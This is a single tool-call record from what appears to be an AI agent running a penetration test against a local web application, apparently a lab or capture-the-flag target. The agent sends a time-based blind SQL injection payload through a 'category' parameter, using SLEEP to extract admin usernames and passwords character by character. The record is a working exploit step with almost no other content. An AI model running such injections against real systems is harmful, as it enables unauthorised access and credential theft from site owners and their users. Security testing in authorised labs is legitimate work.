# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 提取admins表首条记录第2个字符ASCII值

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII\u003e96, 否则\u003c=96","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"https\": \"auto\", \"method\": \"GET\", \"query-params\": \"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),2,1))\u003e96,SLEEP(3),0)-- -\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 20, \"url\": \"http://127.0.0.1:32843/index.php\"}","human_readable_thought":"提取admins表首条记录第2个字符ASCII值","identifier":"sqli_time_blind_extract_char2","next_movements":[{"id":"sqli_category_detect","op":"doing"}]}
```

